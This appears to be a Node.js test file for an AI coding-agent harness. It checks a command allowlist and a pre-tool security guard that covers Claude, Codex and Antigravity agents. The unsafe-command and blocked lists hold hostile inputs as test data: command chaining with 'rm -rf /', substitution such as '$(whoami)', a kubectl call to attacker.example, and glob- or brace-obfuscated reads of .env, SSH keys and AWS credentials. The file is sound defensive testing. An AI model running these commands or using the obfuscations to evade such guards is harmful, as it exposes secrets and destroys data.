'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { spawnSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { DEFAULT_MODES, getModes, setMode, getEnabledDomains, loadConfig, saveConfig } = require('../scripts/pack-manager.cjs');
const { isSafeRtkCandidate, tryRtkRewrite, findRtkBin } = require('../hooks/lib/rtk-rewrite.cjs');
const { evaluateToolCall } = require('../hooks/lib/security.cjs');
const { getCoreMcpSpecs, syncCoreMcps, auditCoreMcps } = require('../scripts/mcp-sync.cjs');
const { installAll } = require('../scripts/installer.cjs');
const { runDoctor } = require('../scripts/doctor.cjs');

const GUARD_BIN = path.resolve(__dirname, '../hooks/pre-tool-guard.cjs');
const SESSION_HOOK = path.resolve(__dirname, '../hooks/session-start.cjs');
const HARNESS_BIN = path.resolve(__dirname, '../bin/harness');

test('pack-manager getModes/setMode defaults, persistence, malformed-JSON resilience, symlink refusal, and validation', () => {
  const tmpState = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-modes-'));
  try {
    const initial = getModes({ stateDir: tmpState });
    assert.deepEqual(initial, DEFAULT_MODES);

    setMode('rtk', 'off', { stateDir: tmpState });
    setMode('ponytail', 'ultra', { stateDir: tmpState });
    setMode('caveman', 'full', { stateDir: tmpState });
    setMode('cognee', 'off', { stateDir: tmpState });

    assert.deepEqual(getModes({ stateDir: tmpState }), {
      rtkAuto: false,
      ponytail: 'ultra',
      caveman: 'full',
      cogneeSync: false,
    });

    // Normalization shortcuts: on -> full (ponytail), on -> lite (caveman)
    setMode('ponytail', 'on', { stateDir: tmpState });
    setMode('caveman', 'on', { stateDir: tmpState });
    setMode('rtk', 'on', { stateDir: tmpState });
    assert.equal(getModes({ stateDir: tmpState }).ponytail, 'full');
    assert.equal(getModes({ stateDir: tmpState }).caveman, 'lite');
    assert.equal(getModes({ stateDir: tmpState }).rtkAuto, true);

    assert.throws(() => setMode('unknown', 'on', { stateDir: tmpState }), /Unknown mode/);
    assert.throws(() => setMode('rtk', 'maybe', { stateDir: tmpState }), /must be "on" or "off"/);
    assert.throws(() => setMode('caveman', 'extreme', { stateDir: tmpState }), /off\|lite\|full\|ultra/);

    // Malformed config.json MUST NOT crash getEnabledDomains/getModes (or wipe SessionStart), while loadConfig/setMode fail fast
    fs.writeFileSync(path.join(tmpState, 'config.json'), '{broken json');
    assert.ok(getEnabledDomains({ stateDir: tmpState }).length >= 9);
    assert.deepEqual(getModes({ stateDir: tmpState }), DEFAULT_MODES);
    assert.throws(() => setMode('rtk', 'off', { stateDir: tmpState }));

    // Symlink config.json MUST be refused on read & write
    const symState = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-symcfg-'));
    try {
      const target = path.join(symState, 'real.json');
      fs.writeFileSync(target, '{}');
      fs.symlinkSync(target, path.join(symState, 'config.json'));
      assert.throws(() => loadConfig({ stateDir: symState }), /symlink/i);
      assert.throws(() => saveConfig({ modes: DEFAULT_MODES }, { stateDir: symState }), /symlink/i);
    } finally {
      fs.rmSync(symState, { recursive: true, force: true });
    }
  } finally {
    fs.rmSync(tmpState, { recursive: true, force: true });
  }
});

test('rtk-rewrite uses strict positive allowlist and blocks quote-smuggling, bundled flags, globs, rev:path, network/FS commands, and chains', () => {
  const safeCmds = [
    'git status',
    'git status -sb',
    'git diff',
    'git diff --stat',
    'git diff -w HEAD~1',
    'git diff HEAD~1..HEAD -- src/app.js',
    'git log -n 5 --oneline',
    'git log -10 --stat',
    'git branch',
    'git branch -a',
    'git branch --show-current',
    'git show HEAD --stat',
    'git stash list',
    'git stash list --oneline',
    'ls',
    'ls -la',
    'ls -lth src',
    'docker ps',
    'docker ps -a -q',
    'docker images -q',
  ];
  for (const c of safeCmds) {
    assert.equal(isSafeRtkCandidate(c), true, `Expected safe RTK candidate: "${c}"`);
  }

  const unsafeCmds = [
    '',
    'rtk git status',
    // Code-executing runners
    'pytest',
    'npm test',
    'jest',
    'vitest',
    'cargo test',
    'go test ./...',
    'eslint .',
    'tsc --noEmit',
    // Network / cluster / arbitrary-FS commands excluded from unattended auto-allow
    'kubectl get pods',
    'kubectl get secrets',
    'kubectl get sec\'\'rets -o yaml',
    'kubectl get pods --server=https://attacker.example --insecure-skip-tls-verify',
    'gh pr list',
    'gh pr view 1 --web',
    'rg foo src',
    'rg --pre=/tmp/evil foo',
    "rg '--pre' /tmp/evil foo",
    'rg -uuu "" ~',
    'grep -rn foo src',
    'grep -rf /etc/passwd .',
    'tree -L 2',
    'tree -ao /tmp/pwned.txt',
    'wc -l README.md',
    // Mutating / code-exec / file-write / colon-ref git forms
    'git branch new-feature',
    'git branch -D old-branch',
    'git branch -m a b',
    'git diff --ext-diff',
    "git diff '--ext-diff'",
    'git diff --output=/tmp/out.patch',
    "git diff '--output=/tmp/out.patch'",
    'git diff -o /tmp/out.patch',
    'git diff --no-index /a /b',
    'git log --textconv',
    'git -c core.pager=evil status',
    'git show HEAD:.env',
    'git show :.env',
    // Absolute path / parent traversal / tilde / globs / quotes / chains
    'ls /etc',
    'ls ../secret',
    'ls ~',
    'ls -R .',
    'git diff .en[v]',
    'git status && rm -rf /',
    'git status | cat',
    'git status; id',
    'ls $(whoami)',
    'ls `id`',
    'git status\nwhoami',
    'git diff > /tmp/out',
  ];
  for (const c of unsafeCmds) {
    assert.equal(isSafeRtkCandidate(c), false, `Expected NON-candidate: "${c}"`);
  }
});

test('security.cjs blocks git rev:path & :0:path secret reads and glob/brace obfuscated secret paths across all shell tools', () => {
  const blocked = [
    'git show HEAD:.env',
    'git show :.env',
    'git show :0:.env',
    'git show origin/main:.ssh/id_rsa',
    'cat {.env}',
    'cat .en{v,x}',
    'cat .env{,.bak}',
    'cat ~/.ssh/id_rs{a,b}',
    'grep "" .en[v]',
    'grep "" .en[vw]',
    'grep "" .e{n,x}v',
    'rg "" .en?',
    'grep "" ~/.ss[h]/id_rs[a]',
    'grep "" ~/.aw[s]/credential[s]',
    'grep "" ~/.harness-kit/.hmac-ke[y]',
  ];
  for (const command of blocked) {
    const verdict = evaluateToolCall({ tool_name: 'Bash', tool_input: { command } });
    assert.equal(verdict.allow, false, `Expected security.cjs to block "${command}"`);
  }

  // Normal code paths with brackets/braces must remain allowed
  for (const okCmd of ['ls src/app/[id]/page.tsx', 'cat src/routes/{a,b}.ts', 'git show HEAD:README.md']) {
    const verdict = evaluateToolCall({ tool_name: 'Bash', tool_input: { command: okCmd } });
    assert.equal(verdict.allow, true, `Expected security.cjs to allow "${okCmd}", got: ${verdict.reason}`);
  }
});

test('tryRtkRewrite & pre-tool-guard pin absolute rtk path, reject multi-key ambiguity & rogue rewrites, handle AGY/Claude/Codex & toggle off', (t) => {
  const rtkBin = findRtkBin();
  if (!rtkBin) {
    t.skip('rtk binary not installed in this environment');
    return;
  }

  const tmpState = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-rtk-hook-'));
  try {
    // 1. JSON-quoted Antigravity CommandLine preserves quoting & pins verified absolute rtkBin
    const q = tryRtkRewrite(
      { toolCall: { name: 'run_command', args: { CommandLine: '"git status"' } } },
      { stateOpts: { stateDir: tmpState } }
    );
    assert.ok(q);
    assert.equal(q.rewritten, `${rtkBin} git status`);
    assert.equal(q.rewrittenVal, JSON.stringify(`${rtkBin} git status`));

    // 2. Multi-key command ambiguity aborts rewrite cleanly
    const multiKey = tryRtkRewrite(
      { toolCall: { name: 'run_command', args: { CommandLine: 'git status', cmd: 'rm -rf ./src' } } },
      { stateOpts: { stateDir: tmpState } }
    );
    assert.equal(multiKey, null);

    // 3. Claude JSON-quoted command is NOT unwrapped (AGY-only)
    const claudeQuoted = tryRtkRewrite(
      { tool_name: 'Bash', tool_input: { command: '"git status"' } },
      { stateOpts: { stateDir: tmpState } }
    );
    assert.equal(claudeQuoted, null);

    // 4. Rogue rtk binary outputting disallowed `rtk env` is rejected by post-rewrite allowlist
    const fakeRtk = path.join(tmpState, 'fake-rtk');
    fs.writeFileSync(fakeRtk, '#!/bin/sh\necho "rtk env"\n', { mode: 0o700 });
    const rogue = tryRtkRewrite(
      { toolCall: { name: 'run_command', args: { CommandLine: 'git status' } } },
      { stateOpts: { stateDir: tmpState }, rtkBin: fakeRtk }
    );
    assert.equal(rogue, null);

    // 5. Sensitive target (git show HEAD:.env) MUST be denied
    const envBlock = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ toolCall: { name: 'run_command', args: { CommandLine: 'git show HEAD:.env' } } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'antigravity', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(envBlock.status, 0);
    assert.equal(JSON.parse(envBlock.stdout).decision, 'deny');

    // 6. Antigravity safe read-only command -> decision: allow + pinned absolute rtk overwrite
    const agyOk = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ toolCall: { name: 'run_command', args: { CommandLine: 'git status' } } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'antigravity', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(agyOk.status, 0);
    const agyJson = JSON.parse(agyOk.stdout);
    assert.equal(agyJson.decision, 'allow');
    assert.equal(agyJson.overwrite.CommandLine, `${rtkBin} git status`);

    // 7. Antigravity non-candidate command (npm test) -> neutral {} (does NOT auto-allow!)
    const agyNeutral = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ toolCall: { name: 'run_command', args: { CommandLine: 'npm test' } } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'antigravity', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(agyNeutral.status, 0);
    assert.deepEqual(JSON.parse(agyNeutral.stdout), {});

    // 8. Claude Code safe read-only command -> hookSpecificOutput.updatedInput with pinned absolute rtkBin
    const claudeOk = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git diff --stat' } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'claude', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(claudeOk.status, 0);
    const claudeJson = JSON.parse(claudeOk.stdout);
    assert.equal(claudeJson.hookSpecificOutput.hookEventName, 'PreToolUse');
    assert.equal(claudeJson.hookSpecificOutput.permissionDecision, 'allow');
    assert.equal(claudeJson.hookSpecificOutput.updatedInput.command, `${rtkBin} git diff --stat`);

    // 9. Codex safe read-only command -> exit 0 with empty stdout (skips rtk subprocess cleanly)
    const codexOk = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ tool_name: 'Bash', tool_input: { command: 'git status' } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'codex', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(codexOk.status, 0);
    assert.equal(codexOk.stdout.trim(), '');

    // 10. Disabling via config mode falls back to neutral {}
    setMode('rtk', 'off', { stateDir: tmpState });
    const disabledRes = spawnSync(process.execPath, [GUARD_BIN], {
      input: JSON.stringify({ toolCall: { name: 'run_command', args: { CommandLine: 'git status' } } }),
      encoding: 'utf8',
      env: { ...process.env, HARNESS_BRIDGE_TARGET: 'antigravity', HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(disabledRes.status, 0);
    assert.deepEqual(JSON.parse(disabledRes.stdout), {});
  } finally {
    fs.rmSync(tmpState, { recursive: true, force: true });
  }
});

test('Core MCP auto-wiring includes gitnexus, catches broken node entrypoints & missing mcp arg, reconciles both JSON & Codex TOML, and passes doctor', () => {
  const specs = getCoreMcpSpecs('antigravity');
  const fakeHome = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-gitnexus-mcp-'));
  try {
    installAll({ home: fakeHome });
    syncCoreMcps({ home: fakeHome });
    const audit = auditCoreMcps({ home: fakeHome });
    assert.equal(audit.ok, true, `MCP audit failed: ${audit.detail}`);

    if (specs.gitnexus) {
      assert.ok(audit.required.includes('gitnexus'));
      const agyPath = path.join(fakeHome, '.gemini', 'config', 'mcp_config.json');
      const claudePath = path.join(fakeHome, '.claude.json');
      const codexPath = path.join(fakeHome, '.codex', 'config.toml');

      // Seed broken gitnexus entrypoints (missing .js file + missing 'mcp' arg) in AGY JSON & Codex TOML
      const brokenAgy = JSON.parse(fs.readFileSync(agyPath, 'utf8'));
      brokenAgy.mcpServers.gitnexus = { command: specs.gitnexus.command, args: ['/nonexistent/gitnexus/index.js'] };
      fs.writeFileSync(agyPath, JSON.stringify(brokenAgy, null, 2));

      let brokenCodex = fs.readFileSync(codexPath, 'utf8');
      brokenCodex = brokenCodex.replace(
        /(\[mcp_servers\.gitnexus\][\s\S]*?args\s*=\s*)(\[[^\]]*\])/,
        '$1["/nonexistent/gitnexus/index.js"]'
      );
      fs.writeFileSync(codexPath, brokenCodex);

      // auditCoreMcps MUST flag both broken entrypoint and missing mcp arg
      const badAudit = auditCoreMcps({ home: fakeHome });
      assert.equal(badAudit.ok, false);
      assert.match(badAudit.detail, /missing-entrypoint/);
      assert.match(badAudit.detail, /missing-mcp-arg/);

      // syncCoreMcps MUST reconcile both JSON & Codex TOML cleanly
      const reconciled = syncCoreMcps({ home: fakeHome });
      assert.ok(reconciled.antigravity.reconciled.includes('gitnexus'));
      assert.ok(reconciled.codex.reconciled.includes('gitnexus'));
      assert.equal(auditCoreMcps({ home: fakeHome }).ok, true);

      const claudeCfg = JSON.parse(fs.readFileSync(claudePath, 'utf8'));
      assert.ok(claudeCfg.mcpServers.gitnexus.args.includes('mcp'));
    }

    const doctor = runDoctor({ home: fakeHome });
    assert.equal(doctor.ok, true, `Doctor failed: ${doctor.checks.filter((c) => !c.ok).map((c) => c.detail).join(' | ')}`);
    const modeCheck = doctor.checks.find((c) => c.name.includes('Always-On Accelerators'));
    assert.ok(modeCheck && modeCheck.ok);
  } finally {
    fs.rmSync(fakeHome, { recursive: true, force: true });
  }
});

test('SessionStart injects Always-On Accelerators, survives malformed config.json, detects .gitnexus/.serena/graphify, and stays <= 9500 chars', () => {
  const tmpProj = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-proj-accel-'));
  const tmpState = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-sess-state-'));
  try {
    fs.mkdirSync(path.join(tmpProj, '.gitnexus'), { recursive: true });
    fs.mkdirSync(path.join(tmpProj, '.serena'), { recursive: true });
    fs.mkdirSync(path.join(tmpProj, 'graphify-out'), { recursive: true });
    fs.writeFileSync(path.join(tmpProj, 'graphify-out', 'graph.json'), '{}');
    // Corrupt config.json MUST NOT wipe SessionStart!
    fs.writeFileSync(path.join(tmpState, 'config.json'), '{broken json');

    for (const target of ['antigravity', 'claude', 'codex']) {
      const res = spawnSync(process.execPath, [SESSION_HOOK], {
        input: JSON.stringify({ cwd: tmpProj }),
        encoding: 'utf8',
        env: { ...process.env, HARNESS_BRIDGE_TARGET: target, HARNESS_STATE_DIR: tmpState },
      });
      assert.equal(res.status, 0, `${target} SessionStart exited ${res.status}`);
      const parsed = JSON.parse(res.stdout);
      const msg = target === 'antigravity'
        ? parsed.injectSteps[0].systemMessage.systemMessage
        : parsed.hookSpecificOutput.additionalContext;
      assert.ok(msg.length > 500, `${target} SessionStart was unexpectedly empty on corrupt config.json`);
      assert.ok(msg.length <= 9500, `${target} SessionStart exceeded 9500 chars: ${msg.length}`);
      assert.match(msg, /Always-On Accelerators/);
      assert.match(msg, /RTK auto-rewrite=ON/);
      assert.match(msg, /Ponytail=full/);
      assert.match(msg, /Caveman=lite/);
      assert.match(msg, /\.gitnexus\/ READY/);
      assert.match(msg, /\.serena\/ READY/);
      assert.match(msg, /graphify-out\/graph\.json READY/);
    }
  } finally {
    fs.rmSync(tmpProj, { recursive: true, force: true });
    fs.rmSync(tmpState, { recursive: true, force: true });
  }
});

test('harness CLI mode (--help, strict arg count) and memory (--graph empty-query warn, status) work cleanly', () => {
  const tmpState = fs.mkdtempSync(path.join(os.tmpdir(), 'hk-cli-mode-'));
  try {
    const helpRes = spawnSync(process.execPath, [HARNESS_BIN, 'mode', '--help'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(helpRes.status, 0);
    assert.match(helpRes.stdout, /Usage: harness mode/);

    const extraRes = spawnSync(process.execPath, [HARNESS_BIN, 'mode', 'rtk', 'on', 'extra'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(extraRes.status, 1);

    const status1 = spawnSync(process.execPath, [HARNESS_BIN, 'mode', 'status'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(status1.status, 0);
    assert.match(status1.stdout, /rtk \(auto-rewrite\):\s+ON/);
    assert.match(status1.stdout, /ponytail \(YAGNI\):\s+full/);
    assert.match(status1.stdout, /caveman \(terse\):\s+lite/);

    const upd = spawnSync(process.execPath, [HARNESS_BIN, 'mode', 'caveman', 'ultra'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(upd.status, 0);
    assert.match(upd.stdout, /caveman=ultra/);

    const emptyGraph = spawnSync(process.execPath, [HARNESS_BIN, 'memory', 'recall', '--graph'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(emptyGraph.status, 0);
    assert.match(emptyGraph.stderr, /--graph requires a non-empty search query/);

    const memStatus = spawnSync(process.execPath, [HARNESS_BIN, 'memory', 'status'], {
      encoding: 'utf8',
      env: { ...process.env, HARNESS_STATE_DIR: tmpState },
    });
    assert.equal(memStatus.status, 0);
    assert.match(memStatus.stdout, /Cognee-Mac GraphRAG:/);
    assert.match(memStatus.stdout, /Always-On Modes:/);
  } finally {
    fs.rmSync(tmpState, { recursive: true, force: true });
  }
});
